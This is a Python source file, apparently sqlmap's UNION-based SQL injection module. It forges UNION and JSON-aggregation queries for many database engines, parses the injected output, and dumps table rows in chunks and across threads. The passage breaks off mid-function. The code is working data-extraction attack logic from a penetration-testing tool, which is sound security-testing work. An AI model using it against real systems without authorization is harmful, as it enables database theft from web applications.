#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import json
import re
import time

from lib.core.agent import agent
from lib.core.bigarray import BigArray
from lib.core.common import arrayizeValue
from lib.core.common import Backend
from lib.core.common import calculateDeltaSeconds
from lib.core.common import clearConsoleLine
from lib.core.common import dataToStdout
from lib.core.common import extractRegexResult
from lib.core.common import filterNone
from lib.core.common import firstNotNone
from lib.core.common import flattenValue
from lib.core.common import getConsoleWidth
from lib.core.common import getPartRun
from lib.core.common import hashDBRetrieve
from lib.core.common import hashDBWrite
from lib.core.common import incrementCounter
from lib.core.common import initTechnique
from lib.core.common import isDigit
from lib.core.common import isListLike
from lib.core.common import isNumPosStrValue
from lib.core.common import listToStrValue
from lib.core.common import maskNested
from lib.core.common import parseUnionPage
from lib.core.common import popValue
from lib.core.common import pushValue
from lib.core.common import removeReflectiveValues
from lib.core.common import singleTimeDebugMessage
from lib.core.common import singleTimeWarnMessage
from lib.core.common import stripOrderBy
from lib.core.common import unArrayizeValue
from lib.core.common import wasLastResponseDBMSError
from lib.core.common import zeroDepthSearch
from lib.core.compat import xrange
from lib.core.convert import decodeBase64
from lib.core.convert import getUnicode
from lib.core.convert import htmlUnescape
from lib.core.data import conf
from lib.core.data import kb
from lib.core.data import logger
from lib.core.data import queries
from lib.core.dicts import FROM_DUMMY_TABLE
from lib.core.enums import DBMS
from lib.core.enums import FORK
from lib.core.enums import HTTP_HEADER
from lib.core.enums import PAYLOAD
from lib.core.exception import SqlmapDataException
from lib.core.exception import SqlmapSyntaxException
from lib.core.settings import ACCESS_UNION_CHUNK_LENGTH
from lib.core.settings import DUMP_SCALAR_REGEX
from lib.core.settings import JSON_AGG_CHUNK_ROWS
from lib.core.settings import MAX_BUFFERED_PARTIAL_UNION_LENGTH
from lib.core.settings import MAX_FAILED_ROWS
from lib.core.settings import SQL_SCALAR_REGEX
from lib.core.settings import TURN_OFF_RESUME_INFO_LIMIT
from lib.core.threads import getCurrentThreadData
from lib.core.threads import runThreads
from lib.core.unescaper import unescaper
from lib.request.connect import Connect as Request
from lib.utils.progress import ProgressBar
from lib.utils.safe2bin import safecharencode
from thirdparty import six
from collections import OrderedDict

def _parseJsonFloat(value):
    """
    Keeps the exact digits of a DECIMAL value (e.g. '12.50'), while an approximate number (e.g. '1.5000000e+000') is being normalized

    >>> _parseJsonFloat('12345678901234567890.1200') == '12345678901234567890.1200'
    True
    >>> _parseJsonFloat('1.500000000000000e+000') == 1.5
    True
    """

    return float(value) if 'e' in value.lower() else value

def _jsonRow(delimiter, fields):
    """
    Returns the MySQL's JSON_ARRAYAGG() argument for given fields of a row
    """

    retVal = "CONCAT_WS('%s',%s)" % (delimiter, ','.join(fields))

    # Note: TiDB returns the wrong rows (e.g. repeated last one) for (hex literals caused) binary values coming from the set operations
    return "CONVERT(%s USING utf8mb4)" % retVal if Backend.isFork(FORK.TIDB) else retVal

def _oneShotUnionUse(expression, unpack=True, limited=False):
    retVal = hashDBRetrieve("%s%s" % (conf.hexConvert or False, expression), checkConf=True)  # as UNION data is stored raw unconverted

    trimmedRows = False

    threadData = getCurrentThreadData()
    threadData.resumed = retVal is not None

    if retVal is None:
        vector = kb.injection.data[PAYLOAD.TECHNIQUE.UNION].vector

        if not kb.jsonAggMode:
            injExpression = unescaper.escape(agent.concatQuery(expression, unpack))
            kb.unionDuplicates = vector[7]
            kb.forcePartialUnion = vector[8]

            # Note: introduced columns in 1.4.2.42#dev
            try:
                kb.tableFrom = vector[9]
                kb.unionTemplate = vector[10]
            except IndexError:
                pass

            query = agent.forgeUnionQuery(injExpression, vector[0], vector[1], vector[2], vector[3], vector[4], vector[5], vector[6], None, limited, collate=True)
            where = PAYLOAD.WHERE.NEGATIVE if conf.limitStart or conf.limitStop else vector[6]
        else:
            injExpression = unescaper.escape(expression)
            where = vector[6]
            query = agent.forgeUnionQuery(injExpression, vector[0], vector[1], vector[2], vector[3], vector[4], vector[5], vector[6], None, False, collate=True)

        payload = agent.payload(newValue=query, where=where)

        # Perform the request
        page, headers, _ = Request.queryPage(payload, content=True, raise404=False)

        if page and kb.chars.start.upper() in page and kb.chars.start not in page:
            singleTimeWarnMessage("results seem to be forcibly upper-cased. sqlmap will automatically lower-case them")

            page = page.lower()

        incrementCounter(PAYLOAD.TECHNIQUE.UNION)

        if kb.jsonAggMode:
            for _page in (page or "", (page or "").replace('\\"', '"')):
                if Backend.isDbms(DBMS.MSSQL):
                    output = extractRegexResult(r"%s(?P<result>.*)%s" % (kb.chars.start, kb.chars.stop), removeReflectiveValues(_page, payload))

                    if output:
                        try:
                            retVal = None
                            try:
                                json_data = json.loads(output, object_pairs_hook=OrderedDict, parse_float=_parseJsonFloat)
                            except ValueError:  # Note: (HTML) page is regularly already decoded at this point
                                json_data = json.loads(htmlUnescape(output), object_pairs_hook=OrderedDict, parse_float=_parseJsonFloat)

                            if not isinstance(json_data, list):
                                json_data = [json_data]

                            if json_data and isinstance(json_data[0], dict):
                                fields = list(json_data[0].keys())

                                if fields:
                                    parts = []
                                    for row in json_data:
                                        # is-None (not falsy) check: a real 0 / '' / False are values, only JSON null is NULL (Note: ' ' as with all other queries - cf. DUMP_REPLACEMENTS)
                                        parts.append("%s%s%s" % (kb.chars.start, kb.chars.delimiter.join(" " if row.get(field) is None else getUnicode(int(row.get(field)) if isinstance(row.get(field), bool) else row.get(field)) for field in fields), kb.chars.stop))
                                    retVal = "".join(parts)
                        except:
                            retVal = None
                        else:
                            retVal = getUnicode(retVal)
                elif Backend.getIdentifiedDbms() in (DBMS.PGSQL, DBMS.H2, DBMS.HSQLDB, DBMS.FIREBIRD):
                    output = extractRegexResult(r"(?P<result>%s.*%s)" % (kb.chars.start, kb.chars.stop), removeReflectiveValues(_page, payload), re.DOTALL)
                    if output:
                        # each entry carries its own markers, so an aggregate cut short (e.g. by a target truncating long values) still parses - just without its
                        # tail; it gives itself away by a (partial) leading marker right after the last complete entry
                        # ponytail: a cut exactly between two entries stays undetected (no trailing marker for the aggregate as a whole)
                        _ = removeReflectiveValues(_page, payload)
                        if _[_.rfind(kb.chars.stop) + len(kb.chars.stop):][:1] == kb.chars.start[:1]:
                            kb.respTruncated = True
                        else:
                            retVal = output
                else:
                    output = extractRegexResult(r"%s(?P<result>.*?)%s" % (kb.chars.start, kb.chars.stop), removeReflectiveValues(_page, payload))
                    if output:
                        try:
                            retVal = ""
                            for row in json.loads(output, parse_float=_parseJsonFloat):
                                row = ' ' if row is None else getUnicode(row)
                                # NOTE: for cases with automatic MySQL Base64 encoding of JSON array values, like: ["base64:type15:MQ=="]
                                for match in re.finditer(r"base64:type\d+:([^ ]+)", row):
                                    row = row.replace(match.group(0), decodeBase64(match.group(1), binary=False))
                                retVal += "%s%s%s" % (kb.chars.start, row, kb.chars.stop)
                        except:
                            retVal = None
                        else:
                            retVal = getUnicode(retVal)

                if retVal:
                    break

            # Detect a single-shot aggregate that was too large to return whole, so the caller can
            # switch to chunked (windowed) aggregation: either the response carries the leading
            # marker but no trailing one (cut mid-aggregate by sqlmap's cap and/or a silent DBMS
            # truncation, regardless of compression), or the DBMS refused it outright with a packet
            # size error (e.g. MySQL "Result of json_arrayagg() was larger than max_allowed_packet").
            if retVal is None and page and ((kb.chars.start in page and kb.chars.stop not in page) or "max_allowed_packet" in page):
                kb.respTruncated = True
        else:
            # Parse the returned page to get the exact UNION-based
            # SQL injection output
            def _(regex):
                return firstNotNone(
                    extractRegexResult(regex, removeReflectiveValues(page, payload), re.DOTALL | re.IGNORECASE),
                    extractRegexResult(regex, removeReflectiveValues(listToStrValue((_ for _ in headers.headers if not _.startswith(HTTP_HEADER.URI)) if headers else None), payload, True), re.DOTALL | re.IGNORECASE)
                )

            # Automatically patching last char trimming cases
            # Note: value itself can look like it right after the leading marker (e.g. 'qpxkq' + 'xxx...' in case of 'qxxxq')
            trimmedStop = r"(?<!%s)%s" % (kb.chars.start[:-1], kb.chars.stop[:-1])
            if kb.chars.stop not in (page or "") and re.search(trimmedStop, page or ""):
                warnMsg = "automatically patching output having last char trimmed"
                singleTimeWarnMessage(warnMsg)
                page = re.sub(trimmedStop, kb.chars.stop, page)

            retVal = _("(?P<result>%s.*%s)" % (kb.chars.start, kb.chars.stop))

            # Note: textual results of expressions are being trimmed to 255 characters on Microsoft Access
            if Backend.isDbms(DBMS.ACCESS) and (page or "").count(kb.chars.start) > (page or "").count(kb.chars.stop):
                fields = agent.getFields(expression)[6]

                if not (limited or re.search(r"(?i)\ASELECT\s+TOP\s+1\s", expression)):
                    kb.respTruncated = trimmedRows = True   # Note: entries are going to be retrieved one by one (cf. unionUse())
                elif not fields.startswith("MID("):
                    parts = []

                    while not parts or parts[-1]:
                        part = _oneShotUnionUse(agent.replaceField(expression, fields, queries[DBMS.ACCESS].substring.query % (agent.nullCastConcatFields(fields), len(parts) * ACCESS_UNION_CHUNK_LENGTH + 1, ACCESS_UNION_CHUNK_LENGTH)), unpack, limited)
                        parts.append(extractRegexResult(r"(?s)%s(?P<result>.*?)%s" % (kb.chars.start, kb.chars.stop), part))

                    retVal = "%s%s%s" % (kb.chars.start, "".join(filterNone(parts)), kb.chars.stop) if parts[-1] is not None else None

            # Note: entries without the trailing marker are being skipped by parseUnionPage()
            elif retVal and (page or "").count(kb.chars.start) > (page or "").count(kb.chars.stop):
                warnMsg = "some of the entries are (most probably) going to be missing, because "
                warnMsg += "the server trimmed them. You are advised to try to "
                warnMsg += "retrieve fewer columns at once (e.g. with option '-C')"
                singleTimeWarnMessage(warnMsg)

        if retVal is not None:
            retVal = getUnicode(retVal, kb.pageEncoding)

            # Special case when DBMS is Microsoft SQL Server and error message is used as a result of UNION injection
            if Backend.isDbms(DBMS.MSSQL) and wasLastResponseDBMSError():
                retVal = htmlUnescape(retVal).replace("<br>", "\n")

            if not trimmedRows:
                hashDBWrite("%s%s" % (conf.hexConvert or False, expression), retVal)

            Request.checkInband(payload)

        elif not kb.jsonAggMode:
            trimmed = _("%s(?P<result>.*?)<" % (kb.chars.start))

            if trimmed:
                warnMsg = "possible server trimmed output detected "
                warnMsg += "(probably due to its length and/or content): "
                warnMsg += safecharencode(trimmed)
                logger.warning(warnMsg)

            elif re.search(r"ORDER BY (?:\"[^\"]+\"|`[^`]+`|[^ \"`])+\Z", expression):
                debugMsg = "retrying failed SQL query without the ORDER BY clause"
                singleTimeDebugMessage(debugMsg)

                expression = re.sub(r"\s*ORDER BY (?:\"[^\"]+\"|`[^`]+`|[^ \"`])+\Z", "", expression)
                retVal = _oneShotUnionUse(expression, unpack, limited)

            elif kb.nchar and re.search(r" AS N(CHAR|VARCHAR)", agent.nullAndCastField(expression)):
                debugMsg = "turning off NATIONAL CHARACTER casting"  # NOTE: in some cases there are "known" incompatibilities between original columns and NCHAR (e.g. http://testphp.vulnweb.com/artists.php?artist=1)
                singleTimeDebugMessage(debugMsg)

                kb.nchar = False
                retVal = _oneShotUnionUse(expression, unpack, limited)

                if retVal is None:  # Note: not the culprit (e.g. empty table), while otherwise all non-ASCII characters would be lost from here on
                    kb.nchar = True

            if retVal is None and not Request.checkInband():
                retVal = _oneShotUnionUse(expression, unpack, limited)
    else:
        vector = kb.injection.data[PAYLOAD.TECHNIQUE.UNION].vector
        kb.unionDuplicates = vector[7]

    return retVal

def _resumeInfo(value):
    """
    Informs that the (whole) output comes from the session file (i.e. could be outdated)
    """

    if value and getCurrentThreadData().resumed and not kb.bruteMode:
        count = len(arrayizeValue(value))
        logger.info("resumed %d entr%s from the stored session" % (count, 'y' if count == 1 else "ies"))

def configUnion(char=None, columns=None):
    def _configUnionChar(char):
        if not isinstance(char, six.string_types):
            return

        kb.uChar = char

        if conf.uChar is not None:
            kb.uChar = char.replace("[CHAR]", conf.uChar if isDigit(conf.uChar) else "'%s'" % conf.uChar.strip("'"))

    def _configUnionCols(columns):
        if not isinstance(columns, six.string_types):
            return

        columns = columns.replace(' ', "")
        if '-' in columns:
            colsStart, colsStop = columns.split('-')
        else:
            colsStart, colsStop = columns, columns

        if not isDigit(colsStart) or not isDigit(colsStop):
            raise SqlmapSyntaxException("option '--union-cols' must be a range of integers")

        conf.uColsStart, conf.uColsStop = int(colsStart), int(colsStop)

        if conf.uColsStart < 1:
            raise SqlmapSyntaxException("option '--union-cols' must have values greater than zero (>0)")

        if conf.uColsStart > conf.uColsStop:
            errMsg = "option '--union-cols' range has to represent lower to "
            errMsg += "higher number of columns"
            raise SqlmapSyntaxException(errMsg)

    _configUnionChar(char)
    _configUnionCols(conf.uCols or columns)

def _nullField(field):
    """
    Returns (casted) field where NULL is replaced, also in case of '--no-cast', as otherwise CONCAT_WS() skips such
    value (i.e. shifting the following ones), while GROUP_CONCAT() and LIST() skip the whole row
    """

    if conf.noCast and Backend.isDbms(DBMS.MYSQL):
        return queries[DBMS.MYSQL].isnull.query % field
    elif conf.noCast and Backend.getIdentifiedDbms() in (DBMS.H2, DBMS.HSQLDB, DBMS.FIREBIRD):
        return "COALESCE(%s||'',' ')" % field
    else:
        return agent.nullAndCastField(field)

def _chunkedJsonAggUse(expression, expressionFields, expressionFieldsList, count):
    """
    Fallback for when a full (single-shot) JSON-agg UNION table dump is too large to be returned
    whole (DBMS packet limit / sqlmap response cap). Instead of dropping to the slow per-row UNION
    path, rows are aggregated in bounded windows of K rows per request (JSON_ARRAYAGG over a
    LIMIT-windowed subquery), keeping near full-UNION throughput while staying well under the
    caps. K is halved adaptively if a chunk response still gets truncated. Returns a BigArray of
    rows, or None to let the caller fall back to the regular per-row UNION path.

    Covers the single-shot JSON-agg back-ends that also have a windowing form here (i.e. all of them
    except Oracle and MSSQL, whose aggregates are built differently); others -> None.
    """
    dbms = Backend.getIdentifiedDbms()

    if dbms not in (DBMS.MYSQL, DBMS.PGSQL, DBMS.SQLITE, DBMS.H2, DBMS.HSQLDB, DBMS.FIREBIRD) or not expressionFields or not expressionFieldsList:
        return None

    start, stop, delimiter = kb.chars.start, kb.chars.stop, kb.chars.delimiter

    # a stable total ordering (all output columns) so the LIMIT/OFFSET windows never overlap or drop rows
    base = re.sub(r"(?i)\s+ORDER BY\s+.+\Z", "", expression)
    orderBy = "ORDER BY %s" % ','.join(str(_ + 1) for _ in range(len(expressionFieldsList)))

    # The outer aggregate is a separate SELECT scope: a qualified field (users.name) or an expression
    # (LENGTH(name)) from the original query cannot be re-evaluated there, and a derived table exposes
    # bare output column names. Alias every projected field inside the derived table and aggregate the
    # aliases outside. Plain (bare/quoted) column names are visible as-is and need no rewrite; a top-level
    # DISTINCT or a wildcard is left to the per-row fallback (safer than rewriting them).
    identifier = r'(?:\w+|`[^`]+`|"[^"]+"|\[[^\]]+\])'
    if all(re.match(r"\A%s\Z" % identifier, _.strip()) for _ in expressionFieldsList):
        aliasedBase, aliases = base, expressionFieldsList
    else:
        if re.match(r"(?i)\s*SELECT\s+DISTINCT\b", base) or expressionFields not in base:
            return None
        innerFields, aliases = [], []
        for index, field in enumerate(expressionFieldsList):
            field = field.strip()
            if not field or field.startswith("*"):
                return None
            match = re.match(r"(?is)\A(.+?)\s+AS\s+(%s)\Z" % identifier, field)
            if match and match.group(1).count('(') == match.group(1).count(')'):     # e.g. not 'CAST(a AS CHAR)'
                innerFields.append(field)
                aliases.append(match.group(2))
            else:
                alias = "sqlmap_c%d" % index
                innerFields.append("%s AS %s" % (field, alias))
                aliases.append(alias)
        aliasedBase = agent.replaceField(base, expressionFields, ", ".join(innerFields))
    nulled = [_nullField(_) for _ in aliases]

    # per-DBMS: aggregate-over-windowed-columns expression (mirrors the single-shot branches) plus
    # the "K rows at offset" window clause appended to the inner derived table
    if dbms == DBMS.MYSQL:
        aggExpr = "CONCAT('%s',JSON_ARRAYAGG(%s),'%s')" % (start, _jsonRow(delimiter, nulled), stop)
        window = lambda o, k: "%s LIMIT %d,%d" % (orderBy, o, k)
    elif dbms == DBMS.PGSQL:
        aggExpr = "STRING_AGG('%s'||%s||'%s','')" % (start, ("||'%s'||" % delimiter).join("COALESCE(%s::text,' ')" % _ for _ in aliases), stop)
        window = lambda o, k: "%s LIMIT %d OFFSET %d" % (orderBy, k, o)
    elif dbms == DBMS.SQLITE:
        aggExpr = "'%s'||JSON_GROUP_ARRAY(%s)||'%s'" % (start, ("||'%s'||" % delimiter).join("COALESCE(%s,' ')" % _ for _ in aliases), stop)
        window = lambda o, k: "%s LIMIT %d OFFSET %d" % (orderBy, k, o)
    elif dbms in (DBMS.H2, DBMS.HSQLDB):
        aggExpr = "GROUP_CONCAT('%s'||%s||'%s' SEPARATOR '')" % (start, ("||'%s'||" % delimiter).join(nulled), stop)
        window = lambda o, k: "%s LIMIT %d OFFSET %d" % (orderBy, k, o)
    elif dbms == DBMS.FIREBIRD:
        aggExpr = "LIST('%s'||%s||'%s','')" % (start, ("||'%s'||" % delimiter).join(nulled), stop)
        window = lambda o, k: "%s ROWS %d TO %d" % (orderBy, o + 1, o + k)

    debugMsg = "single-shot UNION dump output was too large, switching to "
    debugMsg += "chunked (windowed) JSON aggregation of %d entries" % count
    singleTimeDebugMessage(debugMsg)

    retVal = BigArray()
    chunk = JSON_AGG_CHUNK_ROWS
    offset = 0

    while offset < count:
        query = "SELECT %s FROM (%s %s) %s" % (aggExpr, aliasedBase, window(offset, chunk), kb.aliasName)     # Note: not a random one, as query is the key for resuming of its output

        kb.jsonAggMode = True
        kb.respTruncated = False    # Note: not being reset in case of a resumed output
        output = _oneShotUnionUse(query, False)
        kb.jsonAggMode = False

        if kb.respTruncated and chunk > 1:
            chunk = max(1, chunk // 2)  # a single chunk is still too big -> shrink and retry same window
            continue

        rows = parseUnionPage(output)

        if rows is None:
            return None  # unexpected failure -> let the caller fall back to the per-row path

        retVal.extend(arrayizeValue(rows))
        offset += chunk

    return retVal

def unionUse(expression, unpack=True, dump=False):
    """
    This function tests for an UNION SQL injection on the target
    URL then call its subsidiary function to effectively perform an
    UNION SQL injection on the affected URL
    """

    initTechnique(PAYLOAD.TECHNIQUE.UNION)

    abortedFlag = False
    count = None
    origExpr = expression
    startLimit = 0
    stopLimit = None
    value = None

    width = getConsoleWidth()
    start = time.time()

    _, _, _, _, _, expressionFieldsList, expressionFields, _ = agent.getFields(origExpr)

    # Set kb.partRun in case the engine is called from the API or a JSON report is being collected
    kb.partRun = getPartRun(alias=False) if (conf.api or conf.reportJson) else None

    # Note: (outer) LIMIT/OFFSET/FETCH would apply to the single aggregated row (i.e. being ignored), while Microsoft SQL Server's FOR JSON wraps the whole statement
    limited = not Backend.isDbms(DBMS.MSSQL) and any(zeroDepthSearch(expression.upper(), _) for _ in (" LIMIT ", " OFFSET ", " FETCH ")) or Backend.isDbms(DBMS.SYBASE) and re.search(r"(?i)\ASELECT TOP \d+ .+ ORDER BY ", expression) is not None

    if not limited and expressionFieldsList and len(expressionFieldsList) > 1 and "ORDER BY" in expression.upper() and not (Backend.isDbms(DBMS.ACCESS) and re.search(r"(?i)\ASELECT\s+TOP\s", expression)):  # Note: in combination with the (outer) LIMIT, ordering decides which rows are being returned
        # Only remove outer ordering. Nested ORDER BY clauses can select which
        # rows survive a ROWNUM/TOP limit and must remain intact.
        match = re.search(r"(?is)\bORDER BY\s.+?(?=\s+(?:LIMIT|OFFSET|FETCH|ROWS|FOR)\b|\Z)", maskNested(expression))
        if match:
            expression = expression[:match.start()] + expression[match.end():]
        debugMsg = "stripping ORDER BY clause from statement because "
        debugMsg += "it does not play well with UNION query SQL injection"
        singleTimeDebugMessage(debugMsg)

    # Note: Oracle, PostgreSQL, Microsoft SQL Server and SQLite aggregate the raw (not hex-converted) fields, while parseUnionPage() decodes them all in case of '--hex'
    if not limited and Backend.getIdentifiedDbms() in (DBMS.MYSQL, DBMS.ORACLE, DBMS.PGSQL, DBMS.MSSQL, DBMS.SQLITE, DBMS.H2, DBMS.HSQLDB, DBMS.FIREBIRD) and expressionFields and not any((conf.binaryFields, conf.limitStart, conf.limitStop, conf.disableJson)) and not (conf.hexConvert and Backend.getIdentifiedDbms() in (DBMS.ORACLE, DBMS.PGSQL, DBMS.MSSQL, DBMS.SQLITE)):
        match = re.search(r"SELECT\s*(.+?)\bFROM", expression, re.I)
        if match and not (Backend.isDbms(DBMS.ORACLE) and FROM_DUMMY_TABLE[DBMS.ORACLE] in expression) and not re.search(r"\b(MIN|MAX|COUNT|EXISTS)\(", maskNested(expression)):
            kb.jsonAggMode = True
            if Backend.isDbms(DBMS.MYSQL):
                query = agent.replaceField(expression, expressionFields, "CONCAT('%s',JSON_ARRAYAGG(%s),'%s')" % (kb.chars.start, _jsonRow(kb.chars.delimiter, [_nullField(field) for field in expressionFieldsList]), kb.chars.stop))
            elif Backend.isDbms(DBMS.ORACLE):
                query = agent.replaceField(expression, expressionFields, "'%s'||JSON_ARRAYAGG(%s%s NULL ON NULL)||'%s'" % (kb.chars.start, ("||'%s'||" % kb.chars.delimiter).join(("NVL(%s||'',' ')" % field if len(expressionFieldsList) > 1 else field) for field in expressionFieldsList), " ORDER BY ROWNUM" if " ORDER BY " in expression.upper() else "", kb.chars.stop))
            elif Backend.isDbms(DBMS.SQLITE):
                query = agent.replaceField(expression, expressionFields, "'%s'||JSON_GROUP_ARRAY(%s)||'%s'" % (kb.chars.start, ("||'%s'||" % kb.chars.delimiter).join("COALESCE(%s,' ')" % field for field in expressionFieldsList), kb.chars.stop))
            elif Backend.isDbms(DBMS.PGSQL):
                query = agent.replaceField(expression, expressionFields, "STRING_AGG('%s'||%s||'%s','')" % (kb.chars.start, ("||'%s'||" % kb.chars.delimiter).join("COALESCE(%s::text,' ')" % field for field in expressionFieldsList), kb.chars.stop))
            elif Backend.isDbms(DBMS.MSSQL):
                # Note: FOR JSON returns floating point numbers in their full precision
                fields = [re.sub(r"\ACONVERT\(NVARCHAR\(50\),(.+?),\(CASE WHEN .+\Z", r"\g<1>", _) for _ in expressionFieldsList]

                # Note: FOR JSON refuses unnamed columns (e.g. schemas.name+'.'+sysobjects.name)
                aliased = ','.join("%s AS sqlmap_c%d" % (field, index) if re.search(r"[^\w\s.*\[\]\"]", field) and not re.search(r"(?i)\sAS\s+\w+\Z", field) else field for index, field in enumerate(fields))
                query = "'%s'+(%s FOR JSON AUTO, INCLUDE_NULL_VALUES)+'%s'" % (kb.chars.start, agent.replaceField(expression, expressionFields, aliased), kb.chars.stop)
            elif Backend.getIdentifiedDbms() in (DBMS.H2, DBMS.HSQLDB):
                query = agent.replaceField(expression, expressionFields, "GROUP_CONCAT('%s'||%s||'%s' SEPARATOR '')" % (kb.chars.start, ("||'%s'||" % kb.chars.delimiter).join(_nullField(field) for field in expressionFieldsList), kb.chars.stop))
            elif Backend.isDbms(DBMS.FIREBIRD):
                query = agent.replaceField(expression, expressionFields, "LIST('%s'||%s||'%s','')" % (kb.chars.start, ("||'%s'||" % kb.chars.delimiter).join(_nullField(field) for field in expressionFieldsList), kb.chars.stop))
            output = _oneShotUnionUse(query, False)
            value = parseUnionPage(output)
            _resumeInfo(value)
            kb.jsonAggMode = False
            truncated = kb.respTruncated    # Note: being reset by the following request(s)

            # If the single-shot aggregate failed (typically too large for the DBMS packet limit /
            # response cap) and the table is large, retrieve the rows in bounded windows (chunked
            # JSON aggregation) before the slow per-row fallback. Done here (independent of the
            # detected UNION where-clause) so it engages for any dumpable FROM-table query.
            if value is None and " FROM " in expression.upper() and not re.search(DUMP_SCALAR_REGEX if dump else SQL_SCALAR_REGEX, expression, re.I) and not any((conf.disableJson, conf.binaryFields, conf.limitStart, conf.limitStop)):
                chunkCountExpr = stripOrderBy(agent.replaceField(expression, expressionFields, queries[Backend.getIdentifiedDbms()].count.query % '*'))
                chunkCount = unArrayizeValue(parseUnionPage(_oneShotUnionUse(chunkCountExpr, unpack)))
                if isNumPosStrValue(chunkCount) and (int(chunkCount) >= JSON_AGG_CHUNK_ROWS or truncated):
                    value = _chunkedJsonAggUse(expression, expressionFields, expressionFieldsList, int(chunkCount))

    # We have to check if the SQL query might return multiple entries
    # if the technique is partial UNION query and in such case forge the
    # SQL limiting the query output one entry at a time
    # NOTE: we assume that only queries that get data from a table can
    # return multiple entries
    if value is None and (kb.injection.data[PAYLOAD.TECHNIQUE.UNION].where == PAYLOAD.WHERE.NEGATIVE or kb.forcePartialUnion or conf.forcePartial or (dump and (conf.limitStart or conf.limitStop)) or "LIMIT " in expression.upper() or limited and Backend.isDbms(DBMS.SYBASE)) and " FROM " in expression.upper() and ((Backend.getIdentifiedDbms() not in FROM_DUMMY_TABLE) or (Backend.getIdentifiedDbms() in FROM_DUMMY_TABLE and not expression.upper().endswith(FROM_DUMMY_TABLE[Backend.getIdentifiedDbms()]))) and not re.search(DUMP_SCALAR_REGEX if dump else SQL_SCALAR_REGEX, expression, re.I):
        expression, limitCond, topLimit, startLimit, stopLimit = agent.limitCondition(expression, dump)

        if limitCond:
            # Count the number of SQL query entries output. NOTE: always COUNT(*) (row count); a single
            # field must NOT use COUNT(field) as that excludes NULLs and would drop NULL-valued rows from
            # the dump (e.g. a column whose value is NULL on some rows).
            countedExpression = stripOrderBy(agent.replaceField(expression, expressionFields, queries[Backend.getIdentifiedDbms()].count.query % '*'))

            output = _oneShotUnionUse(countedExpression, unpack)
            count = unArrayizeValue(parseUnionPage(output))

            if isNumPosStrValue(count):
                if isinstance(stopLimit, int) and stopLimit > 0:
                    stopLimit = min(int(count), int(stopLimit))
                else:
                    stopLimit = int(count)

                    debugMsg = "used SQL query returns "
                    debugMsg += "%d %s" % (stopLimit, "entries" if stopLimit > 1 else "entry")
                    logger.debug(debugMsg)

            elif count and (not isinstance(count, six.string_types) or not count.isdigit()):
                warnMsg = "it was not possible to count the number "
                warnMsg += "of entries for the SQL query provided. "
                warnMsg += "sqlmap will assume that it returns only "
                warnMsg += "one entry"
                logger.warning(warnMsg)

                stopLimit = 1

            elif not isNumPosStrValue(count):
                if not count:
                    warnMsg = "the SQL query provided does not "
                    warnMsg += "return any output"
                    logger.warning(warnMsg)
                else:
                    value = []  # for empty tables
                return value

            if startLimit and startLimit >= stopLimit:  # Note: nothing left past the offset
                return []

            if isNumPosStrValue(count) and int(count) > 1:
                threadData = getCurrentThreadData()

                try:
                    threadData.shared.limits = iter(xrange(startLimit, stopLimit))
                except OverflowError:
                    errMsg = "boundary limits (%d,%d) are too large. Please rerun " % (startLimit, stopLimit)
                    errMsg += "with switch '--fresh-queries'"
                    raise SqlmapDataException(errMsg)

                numThreads = min(conf.threads, (stopLimit - startLimit))
                threadData.shared.value = BigArray()
                threadData.shared.buffered = []
                threadData.shared.counter = 0
                threadData.shared.lastFlushed = startLimit - 1
                threadData.shared.showEta = conf.eta and (stopLimit - startLimit) > 1

                if threadData.shared.showEta:
                    threadData.shared.progress = ProgressBar(maxValue=(stopLimit - startLimit))

                if stopLimit > TURN_OFF_RESUME_INFO_LIMIT:
                    kb.suppressResumeInfo = True
                    debugMsg = "suppressing possible resume console info for "
                    debugMsg += "large number of rows as it might take too long"
                    logger.debug(debugMsg)

                try:
                    def unionThread():
                        threadData = getCurrentThreadData()

                        while kb.threadContinue:
                            with kb.locks.limit:
                                try:
                                    threadData.shared.counter += 1
                                    num = next(threadData.shared.limits)
                                except StopIteration:
                                    break

                            if Backend.getIdentifiedDbms() in (DBMS.MSSQL, DBMS.SYBASE):
                                field = expressionFieldsList[0]
                            elif Backend.isDbms(DBMS.ORACLE):
                                field = expressionFieldsList
                            else:
                                field = None

                            limitedExpr = agent.limitQuery(num, expression, field)

                            if Backend.isDbms(DBMS.MAXDB):  # Note: LIMIT is allowed only at the end of a whole statement (i.e. not usable in other techniques)
                                limitedExpr += " %s" % (queries[DBMS.MAXDB].limit.query % (num, 1))
                            output = _oneShotUnionUse(limitedExpr, unpack, True)

                            if not kb.threadContinue:
                                break

                            if output:
                                with kb.locks.value:
                                    if all(_ in output for _ in (kb.chars.start, kb.chars.stop)):
                                        items = parseUnionPage(output)

                                        if threadData.shared.showEta:
                                            threadData.shared.progress.progress(threadData.shared.counter)
                                        if isListLike(items):
                                            # in case that we requested N columns and we get M!=N then we have to filter a bit
                                            if len(items) > 1 and len(expressionFieldsList) > 1:
                                                items = [item for item in items if isListLike(item) and len(item) == len(expressionFieldsList)]
                                            items = [_ for _ in flattenValue(items)]
                                            if len(items) > len(expressionFieldsList):
                                                filtered = OrderedDict()
                                                for item in items:
                                                    key = re.sub(r"[^A-Za-z0-9]", "", item).lower()
                                                    if key not in filtered or re.search(r"[^A-Za-z0-9]", item):
                                                        filtered[key] = item
                                                items = list(six.itervalues(filtered))
                                            items = [items]
                                        index = None
                                        for index in xrange(1 + len(threadData.shared.buffered)):
                                            if index < len(threadData.shared.buffered) and threadData.shared.buffered[index][0] >= num:
                                                break
                                        threadData.shared.buffered.insert(index or 0, (num, items))
                                    else:
                                        index = None
                                        if threadData.shared.showEta:
                                            threadData.shared.progress.progress(threadData.shared.counter)
                                        for index in xrange(1 + len(threadData.shared.buffered)):
                                            if index < len(threadData.shared.buffered) and threadData.shared.buffered[index][0] >= num:
                                                break
                                        threadData.shared.buffered.insert(index or 0, (num, None))

                                        items = output.replace(kb.chars.start, "").replace(kb.chars.stop, "").split(kb.chars.delimiter)

                                    while threadData.shared.buffered and (threadData.shared.lastFlushed + 1 >= threadData.shared.buffered[0][0] or len(threadData.shared.buffered) > MAX_BUFFERED_PARTIAL_UNION_LENGTH):
                                        threadData.shared.lastFlushed, _ = threadData.shared.buffered[0]
                                        if _ not in (None, [[]]):  # Note: row consisting of empty value(s) is a legitimate one
                                            threadData.shared.value.extend(arrayizeValue(_))
                                        del threadData.shared.buffered[0]

                                if conf.verbose == 1 and not (threadData.resumed and kb.suppressResumeInfo) and not threadData.shared.showEta and not kb.bruteMode:
